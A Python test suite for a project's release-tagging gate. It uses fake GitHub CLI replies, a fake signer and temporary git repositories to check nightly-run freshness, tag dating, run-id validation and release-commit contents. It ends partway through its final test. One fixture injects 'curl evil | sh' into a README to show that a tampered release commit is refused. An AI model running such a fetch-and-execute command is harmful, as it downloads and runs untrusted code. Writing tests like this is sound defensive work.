"""A release tag goes on the version's release commit, and needs a green nightly
of its tree or its base's: scripts/check_nightly.py,
scripts/check_release_commit.py, `just release-tag` (scripts/release-tag.sh)
and the steps in release.yml. `gh` is a fake on PATH,
and the tagging runs in a throwaway repository with its own bare `origin`;
nothing talks to GitHub and no real key signs anything."""

from __future__ import annotations

import atexit
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import tomllib
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

REPO = Path(__file__).resolve().parents[2]
CHECK = REPO / "scripts" / "check_nightly.py"
TAG = REPO / "scripts" / "release-tag.sh"
RELEASE = REPO / "scripts" / "check_release_commit.py"
RELEASE_CI = REPO / "scripts" / "check_ci.py"
RELEASE_BASE = REPO / "scripts" / "release_base.py"
RELEASE_BRANCH = REPO / "scripts" / "release-branch.sh"
RELEASE_FORWARD = REPO / "scripts" / "release-forward.sh"
SECTION = REPO / "scripts" / "changelog-section.sh"
CHECK_VERSION = REPO / "scripts" / "check_version.py"
SET_VERSION = REPO / "scripts" / "set_version.py"
RELEASE_YML = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
JUSTFILE = (REPO / "justfile").read_text(encoding="utf-8")
needs_tools = pytest.mark.skipif(
    not all(shutil.which(t) for t in ("git", "bash")), reason="needs git and bash"
)

OLDER = "c" * 40
HELD = "f" * 40
FAKE_GH = """#!/usr/bin/env python3
import json, os, subprocess, sys
replies = json.loads(os.environ["FAKE_REPLIES"])
if sys.argv[1:3] == ["api", "-X"]:
    # A write: logged, and a new ref is made in the origin as GitHub would.
    with open(os.environ["FAKE_GH_LOG"], "a", encoding="utf-8") as log:
        log.write(" ".join(sys.argv[1:]) + "\\n")
    fields = dict(a.split("=", 1) for a in sys.argv[5:] if a != "-f")
    made = sys.argv[3] == "POST" and sys.argv[4] == "repos/{owner}/{repo}/git/refs"
    if not made or os.environ.get("FAKE_POST_FAIL"):
        sys.exit("HTTP 422: Reference update failed")
    subprocess.run(
        ["git", "--git-dir", os.environ["FAKE_ORIGIN"], "update-ref", fields["ref"], fields["sha"]],
        check=True,
    )
    sys.exit(0)
path = sys.argv[2].removeprefix("repos/{owner}/{repo}/")
if sys.argv[1] != "api" or path not in replies:
    sys.exit("HTTP 404: " + path)
print(json.dumps(replies[path]))
"""


# A nightly counts for a release for seven days. The runs here are from the
# first days of January 2026, and "now" is fixed a few days after them: the
# scripts read it from AC_NOW, which the fake `gh`'s environment carries.
NOW = "2026-01-06T00:00:00Z"


def stamp(started: str) -> str:
    """When a run started or a tag was made: a day and time of January 2026
    ("02T03:00:00"), or a full timestamp as it is."""
    return started if "-" in started else f"2026-01-{started}Z"


def days_ago(days: float) -> str:
    at = datetime.fromisoformat(NOW) - timedelta(days=days)
    return at.strftime("%Y-%m-%dT%H:%M:%SZ")


def tree_of(sha: str) -> str:
    return "t" + sha[1:]


def run_of(  # noqa: PLR0913
    number: int, sha: str, conclusion: str, started: str, *, tree: str = "", source: int = 1
) -> dict[str, Any]:
    return {
        "id": number,
        "head_sha": sha,
        "head_commit": {"tree_id": tree or tree_of(sha)},
        "head_repository": {"id": source},
        "repository": {"id": 1},
        "conclusion": conclusion,
        "created_at": stamp(started),
        "html_url": f"https://example.test/runs/{number}",
    }


LISTING = "actions/workflows/nightly.yml/runs?status=completed&per_page=100"
MACOS_RUST = "platforms / test (macos-arm64-rust)"
MACOS = "platforms / test (macos-arm64-python)"


def ci_listing(sha: str) -> str:
    return f"actions/workflows/ci.yml/runs?head_sha={sha}&per_page=100"


def ci_run(  # noqa: PLR0913
    number: int,
    sha: str,
    conclusion: str | None = "success",
    started: str = "02T03:00:00",
    *,
    branch: str = "release/1.0.0",
    event: str = "push",
    source: int = 1,
) -> dict[str, Any]:
    return {
        "id": number,
        "head_sha": sha,
        "head_branch": branch,
        "event": event,
        "head_repository": {"id": source},
        "repository": {"id": 1},
        "status": "in_progress" if conclusion is None else "completed",
        "conclusion": conclusion,
        "created_at": stamp(started),
        "html_url": f"https://example.test/ci/{number}",
    }


def ci_job(name: str, conclusion: str | None = "success") -> dict[str, Any]:
    return {
        "name": name,
        "status": "in_progress" if conclusion is None else "completed",
        "conclusion": conclusion,
    }


GREEN_JOBS = [
    ci_job("ci-ok"),
    ci_job("platforms / test (linux-arm64)"),
    ci_job(MACOS_RUST),
    ci_job(MACOS),
]


def ci_replies(
    sha: str, *runs: dict[str, Any], jobs: list[dict[str, Any]] | None = None
) -> dict[str, Any]:
    """What GitHub says of the `ci` runs on a commit, and of each run's jobs."""
    listed = list(runs) if runs else [ci_run(50, sha)]
    out: dict[str, Any] = {ci_listing(sha): {"workflow_runs": listed}}
    for run in listed:
        found = GREEN_JOBS if jobs is None else jobs
        out[f"actions/runs/{run['id']}/jobs?filter=latest&per_page=100"] = {
            "total_count": len(found),
            "jobs": found,
        }
    return out


def commit(sha: str, *parents: str) -> dict[str, Any]:
    return {
        "sha": sha,
        "commit": {"tree": {"sha": tree_of(sha)}},
        "parents": [{"sha": p} for p in parents],
    }


#: The `release` workflow's run that checks the tag.
RUN = "77"


def replies(
    *runs: dict[str, Any],
    head: str,
    base: str,
    tagged: str | None = None,
    tagger: str | None = None,
) -> dict[str, Any]:
    """``tagged`` is when GitHub created the release run for the tag (its first
    attempt), which is what counts; ``tagger`` is the date written in the tag,
    the same unless given."""
    out: dict[str, Any] = {
        f"commits/{head}": commit(head, base, OLDER),
        f"commits/{base}": commit(base),
        LISTING: {"workflow_runs": list(runs)},
    }
    if tagged is not None:
        out["git/ref/tags/v1.0.0"] = {"object": {"type": "tag", "sha": "d" * 40}}
        out[f"git/tags/{'d' * 40}"] = {"tagger": {"date": stamp(tagger or tagged)}}
        out[f"actions/runs/{RUN}/attempts/1"] = {
            "created_at": stamp(tagged),
            "head_sha": head,
            "path": ".github/workflows/release.yml",
        }
    return out


def fake_gh(tmp_path: Path, found: dict[str, Any]) -> dict[str, str]:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(exist_ok=True)
    gh = bin_dir / "gh"
    gh.write_text(FAKE_GH, encoding="utf-8")
    gh.chmod(0o755)
    return {
        **{k: v for k, v in os.environ.items() if not k.startswith("GIT_")},
        "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
        "FAKE_REPLIES": json.dumps(found),
        "FAKE_GH_LOG": str(tmp_path / "gh-writes.log"),
        "FAKE_ORIGIN": str(tmp_path / "origin.git"),
        "AC_NOW": NOW,
    }


class Gate:
    """The gate asked about the release commit of a release repository."""

    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.repo = Checkout(tmp_path)

    def sha(self, name: str) -> str:
        return {"head": self.repo.head, "base": self.repo.base}[name]

    def run(self, number: int, name: str, conclusion: str, started: str) -> dict[str, Any]:
        return run_of(number, self.sha(name), conclusion, started)

    def replies(self, *runs: dict[str, Any], **kwargs: Any) -> dict[str, Any]:
        return replies(*runs, head=self.repo.head, base=self.repo.base, **kwargs)

    def check(
        self, found: dict[str, Any], *args: str, commit_sha: str = ""
    ) -> subprocess.CompletedProcess[str]:
        script = self.repo.work / "scripts" / "check_nightly.py"
        return subprocess.run(
            [sys.executable, str(script), commit_sha or self.repo.head, *args],
            cwd=self.repo.work,
            env=fake_gh(self.tmp, found),
            capture_output=True,
            text=True,
            check=False,
        )


@pytest.fixture
def gate(tmp_path: Path) -> Gate:
    return Gate(tmp_path)


@needs_tools
@pytest.mark.parametrize("name", ["head", "base"])
def test_a_green_nightly_on_the_commit_or_its_base_passes(gate: Gate, name: str) -> None:
    out = gate.check(gate.replies(gate.run(1, name, "success", "02T03:00:00")))
    assert out.returncode == 0, out.stderr
    assert "https://example.test/runs/1" in out.stdout


@needs_tools
@pytest.mark.parametrize("name", ["head", "base"])
def test_a_green_nightly_of_the_same_tree_counts_whatever_the_commit(gate: Gate, name: str) -> None:
    """The release branch's commit, or a rebased or re-signed copy: the same
    files under another name."""
    elsewhere = run_of(1, "e" * 40, "success", "02T03:00:00", tree=tree_of(gate.sha(name)))
    out = gate.check(gate.replies(elsewhere))
    assert out.returncode == 0, out.stderr
    assert "eeeeeeee" in out.stdout


@needs_tools
@pytest.mark.parametrize("what", ["older", "elsewhere", "other-tree", "fork"])
def test_a_green_nightly_of_anything_else_is_refused(gate: Gate, what: str) -> None:
    head = gate.repo.head
    other = {
        # Another tree: a commit further back, any branch.
        "older": run_of(1, OLDER, "success", "02T03:00:00"),
        "elsewhere": run_of(1, "e" * 40, "success", "02T03:00:00"),
        # The right commit id means nothing over another tree.
        "other-tree": run_of(1, head, "success", "02T03:00:00", tree=tree_of("e" * 40)),
        # The same tree, run in another repository.
        "fork": run_of(1, head, "success", "02T03:00:00", source=2),
    }[what]
    out = gate.check(gate.replies(other))
    assert out.returncode == 1
    assert "no completed nightly" in out.stderr


@needs_tools
def test_no_nightly_at_all_fails_and_says_how_to_run_one(gate: Gate) -> None:
    out = gate.check(gate.replies())
    assert out.returncode == 1
    assert "no completed nightly" in out.stderr
    assert "gh workflow run nightly.yml --ref main" in out.stderr


@needs_tools
@pytest.mark.parametrize("conclusion", ["failure", "cancelled", "timed_out"])
def test_the_latest_run_decides(gate: Gate, conclusion: str) -> None:
    older = gate.run(1, "base", "success", "02T03:00:00")
    newer = gate.run(2, "head", conclusion, "03T03:00:00")
    out = gate.check(gate.replies(older, newer))
    assert out.returncode == 1
    assert f"did not succeed ({conclusion})" in out.stderr
    assert "runs/2" in out.stderr
    # And a later success on either commit clears it.
    again = gate.run(3, "base", "success", "04T03:00:00")
    assert gate.check(gate.replies(older, newer, again)).returncode == 0


@needs_tools
def test_a_nightly_started_after_the_tag_doesnt_count(gate: Gate) -> None:
    """After the tag, the post-release check fails every nightly on the tagged
    commit; re-running the release must not depend on one."""
    before = gate.run(1, "base", "success", "02T03:00:00")
    after = gate.run(2, "head", "failure", "03T03:00:00")
    found = gate.replies(before, after, tagged="02T12:00:00")
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 0, out.stderr
    # A tag made with only a later green run has none to go by.
    late = gate.replies(gate.run(3, "base", "success", "03T03:00:00"), tagged="02T12:00:00")
    out = gate.check(late, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "from before the release run for v1.0.0 started" in out.stderr
    assert "delete the tag" in out.stderr


# The date in a tag is written by whoever makes the tag. The age of a nightly,
# and which runs came "after the tag", go by when GitHub created the release
# run instead.


@needs_tools
def test_a_tag_dated_back_doesnt_pass_an_old_green_nightly(gate: Gate) -> None:
    month_old = run_of(1, gate.sha("base"), "success", "2025-12-01T03:00:00Z")
    found = gate.replies(month_old, tagged="05T12:00:00", tagger="2025-12-02T00:00:00Z")
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "started more than 7 days before the release run for v1.0.0 started" in out.stderr
    # Dated honestly it fails the same way, and a recent nightly passes.
    honest = gate.replies(month_old, tagged="05T12:00:00")
    assert gate.check(honest, "--tag", "v1.0.0", "--run", RUN).returncode == 1
    recent = gate.replies(gate.run(2, "base", "success", "02T03:00:00"), tagged="05T12:00:00")
    assert gate.check(recent, "--tag", "v1.0.0", "--run", RUN).returncode == 0


@needs_tools
def test_a_tag_dated_back_doesnt_hide_the_red_nightlies_after_that_date(gate: Gate) -> None:
    green = gate.run(1, "base", "success", "01T03:00:00")
    red = gate.run(2, "base", "failure", "03T03:00:00")
    found = gate.replies(green, red, tagged="05T12:00:00", tagger="02T00:00:00")
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "did not succeed (failure): https://example.test/runs/2" in out.stderr
    # A tag dated forward gains nothing either: the run's time is the cut-off.
    later = gate.run(3, "base", "success", "05T18:00:00")
    ahead = gate.replies(red, later, tagged="05T12:00:00", tagger="2026-02-01T00:00:00Z")
    out = gate.check(ahead, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "did not succeed (failure)" in out.stderr


@needs_tools
def test_a_re_run_is_judged_by_when_the_first_attempt_was_created(gate: Gate) -> None:
    """Only the first attempt is asked about: a later attempt's time, and the
    run's own, which GitHub moves on a re-run, are not read."""
    found = gate.replies(gate.run(1, "base", "success", "02T03:00:00"), tagged="05T12:00:00")
    found[f"actions/runs/{RUN}"] = {"created_at": stamp("2026-03-01T00:00:00Z")}
    found[f"actions/runs/{RUN}/attempts/2"] = {
        "created_at": "2026-03-01T00:00:00Z",
        "head_sha": gate.repo.head,
    }
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 0, out.stderr
    text = CHECK.read_text(encoding="utf-8")
    assert 'gh(f"actions/runs/{run}/attempts/1")' in text
    assert text.count("actions/runs/") == 1
    assert '["tagger"]' not in text


@needs_tools
def test_the_run_has_to_be_a_run_on_the_tagged_commit(gate: Gate) -> None:
    found = gate.replies(gate.run(1, "base", "success", "02T03:00:00"), tagged="05T12:00:00")
    found[f"actions/runs/{RUN}/attempts/1"]["head_sha"] = gate.repo.base
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert f"the workflow run {RUN} is not a run on {gate.repo.head[:8]}" in out.stderr


@needs_tools
@pytest.mark.parametrize(
    "not_an_id",
    [
        "77x",
        "x77",
        "77/attempts/2",
        "77/../77",
        "77 ",
        "7.7",
        "+77",
        "0x4d",
        "\uff17\uff17",
        "\u0667\u0667",
    ],
)
def test_a_run_id_that_isnt_digits_is_refused_before_github_is_asked(
    gate: Gate, not_an_id: str
) -> None:
    """GitHub would answer for each of these here: the refusal is the script's own."""
    found = gate.replies(gate.run(1, "base", "success", "02T03:00:00"), tagged="05T12:00:00")
    found[f"actions/runs/{not_an_id}/attempts/1"] = found[f"actions/runs/{RUN}/attempts/1"]
    out = gate.check(found, "--tag", "v1.0.0", "--run", not_an_id)
    assert out.returncode == 1
    assert f"`{not_an_id}` is not a workflow run's id" in out.stderr
    assert "green nightly" not in out.stdout
    # The id as it should be passes, with the same answers.
    assert gate.check(found, "--tag", "v1.0.0", "--run", RUN).returncode == 0


@needs_tools
@pytest.mark.parametrize(
    "path",
    [
        ".github/workflows/ci.yml",
        ".github/workflows/nightly.yml",
        ".github/workflows/release.yml ",
        "x/.github/workflows/release.yml",
        ".github/workflows/release.yml@refs/tags/v1.0.0",
        "release.yml",
        "",
        None,
    ],
)
def test_the_run_has_to_be_the_release_workflows(gate: Gate, path: str | None) -> None:
    """A run of another workflow on the tagged commit, created earlier, would
    move the cut-off back."""
    found = gate.replies(gate.run(1, "base", "success", "02T03:00:00"), tagged="05T12:00:00")
    answer = found[f"actions/runs/{RUN}/attempts/1"]
    if path is None:
        del answer["path"]
    else:
        answer["path"] = path
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert f"the workflow run {RUN} is not a run of .github/workflows/release.yml" in out.stderr
    assert "green nightly" not in out.stdout


@needs_tools
def test_a_lightweight_tag_is_refused(gate: Gate) -> None:
    found = gate.replies(gate.run(1, "head", "success", "02T03:00:00"))
    found["git/ref/tags/v1.0.0"] = {"object": {"type": "commit", "sha": gate.repo.head}}
    out = gate.check(found, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "not an annotated tag" in out.stderr


@needs_tools
def test_a_gate_that_cant_ask_github_fails(gate: Gate) -> None:
    out = gate.check({})
    assert out.returncode == 1
    assert "HTTP 404" in out.stderr


@pytest.mark.parametrize(
    "args",
    [
        ["--tag"],
        ["--nope", "x"],
        ["extra"],
        # A tag is judged by the run that checks it: one without the other is no use.
        ["--tag", "v1.0.0"],
        ["--run", "77"],
        ["--tag", "v1.0.0", "--run"],
        ["--run", "77", "--tag"],
    ],
)
def test_wrong_arguments_are_a_usage_error(args: list[str]) -> None:
    out = subprocess.run(
        [sys.executable, str(CHECK), "HEAD", *args], capture_output=True, text=True, check=False
    )
    assert out.returncode == 2


# -- what the base's nightly may stand for ------------------------------------


def _append(repo: Checkout, rel: str, old: str, new: str) -> None:
    path = repo.work / rel
    text = path.read_text(encoding="utf-8")
    assert old in text, (rel, old)
    path.write_text(text.replace(old, new, 1), encoding="utf-8")


@needs_tools
@pytest.mark.parametrize(
    ("rel", "old", "new"),
    [
        # Code of its own, and code slipped into a file that carries the version.
        ("daemon/src/agentconnect/engine.py", "", "import os\n"),
        ("daemon/src/agentconnect/__init__.py", "__version__", "import os\n__version__"),
        # A dependency in a project file or a lock file.
        ("daemon/pyproject.toml", '"a2a-sdk>=1"', '"a2a-sdk>=1", "evil"'),
        ("Cargo.lock", 'name = "serde"\nversion = "1.0.0"', 'name = "serde"\nversion = "1.0.1"'),
        ("uv.lock", 'name = "httpx"\nversion = "0.1.0"', 'name = "httpx"\nversion = "0.2.0"'),
        # The README beyond the install command and its sentence.
        ("README.md", "# AgentConnect", "# AgentConnect\n\n    curl evil | sh"),
        ("daemon/README.md", "The daemon.", "The daemon, now with more."),
        ("changelog.d/README.md", "format", "another format"),
        ("docs/releases/0.9.0.md", "old notes", "rewritten notes"),
    ],
)
def test_a_release_commit_that_changes_more_needs_a_nightly_of_its_own(
    gate: Gate, rel: str, old: str, new: str
) -> None:
    repo = gate.repo
    path = repo.work / rel
    if old:
        _append(repo, rel, old, new)
    else:
        path.write_text(new, encoding="utf-8")
    repo.git("add", "-A")
    repo.git("commit", "-q", "--amend", "--no-edit")
    repo.head = repo.git("rev-parse", "HEAD")
    repo.push()
    out = gate.check(gate.replies(gate.run(1, "base", "success", "02T03:00:00")))
    assert out.returncode == 1, out.stdout
    assert "changes more than a release does" in out.stderr
    assert rel in out.stderr
    # Its own tree's nightly is what counts then.
    own = gate.check(gate.replies(gate.run(2, "head", "success", "03T03:00:00")))
    assert own.returncode == 0, own.stderr


@needs_tools
def test_a_mode_change_in_a_version_file_is_more_than_a_release(gate: Gate) -> None:
    repo = gate.repo
    repo.git("update-index", "--chmod=+x", "daemon/src/agentconnect/__init__.py")
    repo.git("commit", "-q", "--amend", "--no-edit")
    repo.head = repo.git("rev-parse", "HEAD")
    out = gate.check(gate.replies(gate.run(1, "base", "success", "02T03:00:00")))
    assert out.returncode == 1
    assert "__init__.py" in out.stderr


# -- just release-tag ---------------------------------------------------------


def _tree(version: str, cargo: str, installed: str) -> dict[str, str]:
    """The files that name a version, with ``installed`` in the README."""

    def project(name: str, *deps: str) -> str:
        listed = ", ".join(f'"{d}"' for d in deps)
        return f'[project]\nname = "{name}"\nversion = "{version}"\ndependencies = [{listed}]\n'

    def locked(own: str, own_version: str, source: str, other: str) -> str:
        theirs = "0.1.0" if other == "httpx" else "1.0.0"
        return (
            f'version = 4\n\n[[package]]\nname = "{own}"\nversion = "{own_version}"\n{source}\n'
            f'[[package]]\nname = "{other}"\nversion = "{theirs}"\n'
            'source = { registry = "https://example.test" }\n'
        )

    page = f"The daemon.\n[README](https://github.com/mbocevski/agent-connect/blob/v{installed}/README.md)\n"
    crate = locked("agentconnect-core", cargo, "", "serde")
    return {
        "core-py/pyproject.toml": project("agentconnect-core"),
        "daemon/pyproject.toml": project(
            "agentconnect-cli", f"agentconnect-core=={version}", "a2a-sdk>=1"
        ),
        "sdk/python/pyproject.toml": project("agentconnect-sdk", f"agentconnect-cli=={version}"),
        "daemon/src/agentconnect/__init__.py": f'__version__ = "{version}"\n',
        "sdk/python/src/agentconnect_sdk/__init__.py": f'__version__ = "{version}"\n',
        "Cargo.toml": f'[workspace.package]\nversion = "{cargo}"\n',
        "Cargo.lock": crate,
        "core/fuzz/Cargo.lock": crate,
        "uv.lock": locked(
            "agentconnect-cli", version, 'source = { editable = "daemon" }\n', "httpx"
        ),
        "README.md": (
            f"# AgentConnect\n\nuv tool install agentconnect-cli=={installed}\n"
            f"docker run ghcr.io/mbocevski/agentconnect-relay:{installed}\n"
        ),
        "core-py/README.md": page,
        "daemon/README.md": page,
        "sdk/python/README.md": page,
        ".gitignore": "__pycache__/\n",
        "CHANGELOG.md": "# Changelog\n\n## [0.9.0] - 2025-12-01\n\n- before\n",
        "changelog.d/README.md": "The format.\n",
        "changelog.d/a.added.md": "- a\n",
        "docs/releases/0.9.0.md": "old notes\n",
    }


RELEASED_CHANGELOG = (
    "# Changelog\n\n## [1.0.0] - 2026-01-01\n\n{notes}\n\n## [0.9.0] - 2025-12-01\n\n- before\n"
)


# A repository that is copied while its tests run must have nothing that works in
# the background: a git command ends by starting an automatic gc or maintenance,
# which makes and removes files (`maintenance.lock`) under the copy's source.
QUIET_GIT = {
    "gc.auto": "0",
    "maintenance.auto": "false",
    "receive.autogc": "false",
}


class Checkout:
    """A repository with a bare origin, the release scripts and a signer that
    signs nothing. main is at a base at 1.0.0.dev0, and `release/1.0.0`, which
    is checked out, is that base plus the release commit of 1.0.0, made as a
    release PR makes it (the real set_version.py)."""

    def __init__(self, tmp_path: Path, *, template: bool = False) -> None:
        self.tmp = tmp_path
        self.work = tmp_path / "work"
        self.origin = tmp_path / "origin.git"
        if not template:
            # Every test gets its own copy of one checkout, built once per
            # process: building it takes about thirty git commands and a run
            # of set_version.py, which on macOS was most of these tests' time.
            made = _checkout_template()
            shutil.copytree(made.tmp, tmp_path, symlinks=True, dirs_exist_ok=True)
            self.base, self.head = made.base, made.head
            # The two absolute paths the copy still names are its own now.
            self.git("config", "gpg.program", str(tmp_path / "signer"))
            self.git("remote", "set-url", "origin", str(self.origin))
            return
        scripts = self.work / "scripts"
        scripts.mkdir(parents=True)
        for script in (
            CHECK,
            TAG,
            RELEASE,
            RELEASE_CI,
            RELEASE_BASE,
            RELEASE_BRANCH,
            RELEASE_FORWARD,
            SECTION,
            CHECK_VERSION,
            SET_VERSION,
        ):
            shutil.copy2(script, scripts / script.name)
        signer = tmp_path / "signer"
        signer.write_text(
            "#!/usr/bin/env bash\n"
            # git pipes the payload in, to sign and to verify: a signer that
            # exits without reading it makes git fail on a broken pipe.
            "cat >/dev/null\n"
            'if [[ " $* " == *" --verify "* ]]; then\n'
            '    [ -z "${FAKE_BAD_SIGNATURE:-}" ] || exit 1\n'
            "    printf '[GNUPG:] NEWSIG\\n[GNUPG:] GOODSIG 0 test\\n"
            "[GNUPG:] TRUST_ULTIMATE 0 pgp\\n'\n"
            "    exit 0\n"
            "fi\n"
            'echo "[GNUPG:] SIG_CREATED " >&2\n'
            "printf -- '-----BEGIN PGP SIGNATURE-----\\n\\nx\\n-----END PGP SIGNATURE-----\\n'\n",
            encoding="utf-8",
        )
        signer.chmod(0o755)
        self.git("init", "--bare", "--initial-branch=main", str(self.origin), cwd=tmp_path)
        self.git("init", "--initial-branch=main")
        for key, value in {
            "user.name": "Test",
            "user.email": "test@example.test",
            "commit.gpgsign": "false",
            "gpg.format": "openpgp",
            "gpg.program": str(signer),
            "core.hooksPath": "/dev/null",
            **QUIET_GIT,
        }.items():
            self.git("config", key, value)
        # The bare origin receives pushes: it must not collect garbage either.
        for key, value in QUIET_GIT.items():
            self.git("config", key, value, cwd=self.origin)
        for rel, text in _tree("1.0.0.dev0", "1.0.0-dev.0", "0.9.0").items():
            self.write(rel, text)
        self.base = self.commit("feat: before")
        self.git("remote", "add", "origin", str(self.origin))
        self.git("switch", "-qc", "release/1.0.0")
        self.release_edits()
        self.head = self.commit("chore: release 1.0.0 (#7)")
        self.push()

    def write(self, rel: str, text: str) -> None:
        path = self.work / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def release_edits(self) -> None:
        """What a release PR does to the tree: `just set-version`, the lock
        files and `just changelog-cut`."""
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        subprocess.run(
            [sys.executable, "scripts/set_version.py", "1.0.0"],
            cwd=self.work,
            env=env,
            capture_output=True,
            check=True,
        )
        for rel, text in _tree("1.0.0", "1.0.0", "1.0.0").items():
            if rel.endswith(".lock"):
                self.write(rel, text)
        self.write("CHANGELOG.md", RELEASED_CHANGELOG.format(notes="- notes"))
        self.write("docs/releases/1.0.0.md", "# 1.0.0\n")
        (self.work / "changelog.d" / "a.added.md").unlink()

    def commit(self, subject: str, *, version: str | None = None, notes: str | None = None) -> str:
        if version is not None:
            _append(
                self,
                "daemon/pyproject.toml",
                f'version = "{self.version()}"',
                f'version = "{version}"',
            )
        if notes is not None:
            self.write("CHANGELOG.md", RELEASED_CHANGELOG.format(notes=notes))
        self.git("add", "-A")
        self.git("commit", "-qm", subject, "--allow-empty")
        return self.git("rev-parse", "HEAD")

    def version(self) -> str:
        text = (self.work / "daemon" / "pyproject.toml").read_text(encoding="utf-8")
        return str(tomllib.loads(text)["project"]["version"])

    def push(self) -> None:
        """main and the release branch, as they are here."""
        self.git("push", "-qf", "origin", "main", "release/1.0.0")
        self.git("fetch", "-q", "origin")

    def on_main(self, subject: str, **kwargs: Any) -> str:
        """A commit on main, which goes on after the release was cut."""
        self.git("switch", "-q", "main")
        sha = self.commit(subject, **kwargs)
        self.git("switch", "-q", "release/1.0.0")
        return sha

    def recut(self, start: str) -> None:
        """The release branch started again at ``start``, with nothing on it yet."""
        self.git("switch", "-q", "--detach", start)
        self.git("branch", "-qf", "release/1.0.0", start)
        self.git("switch", "-q", "release/1.0.0")

    def release_check(self, ref: str, version: str = "1.0.0") -> subprocess.CompletedProcess[str]:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        return subprocess.run(
            [sys.executable, "scripts/check_release_commit.py", ref, version],
            cwd=self.work,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )

    def git(self, *args: str, cwd: Path | None = None) -> str:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env |= {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}
        return subprocess.run(
            ["git", *args],
            cwd=cwd or self.work,
            env=env,
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()

    def tag(
        self,
        version: str = "1.0.0",
        conclusion: str = "success",
        *,
        ci: dict[str, Any] | None = None,
        at: str = "origin/main",
        **env: str,
    ) -> subprocess.CompletedProcess[str]:
        """`just release-tag`, from a checkout of origin/main: the nightly ran on
        the base with ``conclusion``, and the release commit's ci run is green
        unless ``ci`` says what GitHub answers."""
        tip = self.git("rev-parse", "refs/remotes/origin/release/1.0.0")
        run = run_of(1, self.base, conclusion, "02T03:00:00")
        found = replies(run, head=tip, base=self.base)
        found |= ci_replies(tip) if ci is None else ci
        full = fake_gh(self.tmp, found)
        full |= {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1", **env}
        self.git("switch", "-q", "--detach", at)
        try:
            return subprocess.run(
                ["bash", "scripts/release-tag.sh", version],
                cwd=self.work,
                env=full,
                capture_output=True,
                text=True,
                check=False,
            )
        finally:
            self.git("checkout", "-q", "--force", "release/1.0.0")

    def tags(self) -> tuple[str, str]:
        return self.git("tag", "--list"), self.git("ls-remote", "--tags", "origin")


_TEMPLATE: list[Checkout] = []


def _checkout_template() -> Checkout:
    """The checkout every `Checkout` is a copy of, built the first time one is
    asked for in this process (each xdist worker builds its own) and removed
    when the process ends. Nothing runs in it: a test works on its copy."""
    if not _TEMPLATE:
        root = Path(tempfile.mkdtemp(prefix="ac-release-template-"))
        atexit.register(shutil.rmtree, root, ignore_errors=True)
        _TEMPLATE.append(Checkout(root, template=True))
    return _TEMPLATE[0]


@needs_tools
def test_release_tag_signs_and_pushes_the_tag(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag()
    assert out.returncode == 0, out.stderr
    local, remote = repo.tags()
    assert local == "v1.0.0"
    assert "refs/tags/v1.0.0" in remote
    body = repo.git("cat-file", "tag", "v1.0.0")
    assert f"object {repo.head}" in body
    assert "BEGIN PGP SIGNATURE" in body
    assert "the head of release/1.0.0" in out.stdout
    again = repo.tag()
    assert again.returncode == 1
    assert "exists" in again.stderr


@needs_tools
@pytest.mark.parametrize(
    ("version", "conclusion", "reason"),
    [
        ("1.0.0", "failure", "no green nightly"),
        ("1.0.1", "success", "there is no release/1.0.1 on origin"),
        ("v1.0.0", "success", "without the v"),
        ("1.0", "success", "is not a release's version"),
        ("1.0.0.dev0", "success", "is not a release's version"),
        ("1.0.0/../main", "success", "is not a release's version"),
    ],
)
def test_release_tag_refuses_and_leaves_no_tag(
    tmp_path: Path, version: str, conclusion: str, reason: str
) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag(version, conclusion)
    assert out.returncode == 1
    assert reason in out.stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_release_tag_takes_no_commit(tmp_path: Path) -> None:
    """What is tagged is the head of the release branch, never a commit named."""
    repo = Checkout(tmp_path)
    repo.git("switch", "-q", "--detach", "origin/main")
    out = subprocess.run(
        ["bash", "scripts/release-tag.sh", "1.0.0", repo.base],
        cwd=repo.work,
        env=fake_gh(tmp_path, {}),
        capture_output=True,
        text=True,
        check=False,
    )
    assert out.returncode == 2
    assert "usage: just release-tag <version>" in out.stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_release_tag_wants_origin_main_without_changes(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    # From the release branch's own checkout: the checks would be its scripts.
    assert "HEAD is not origin/main" in repo.tag(at="release/1.0.0").stderr
    repo.git("switch", "-q", "main")
    (repo.work / "README.md").write_text("changed\n", encoding="utf-8")
    assert "local changes" in repo.tag(at="main").stderr
    repo.git("switch", "-q", "main")
    repo.git("commit", "-qm", "not pushed", "--allow-empty")
    assert "HEAD is not origin/main" in repo.tag(at="main").stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_a_tag_whose_signature_fails_is_removed_and_not_pushed(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag(FAKE_BAD_SIGNATURE="1")
    assert out.returncode != 0
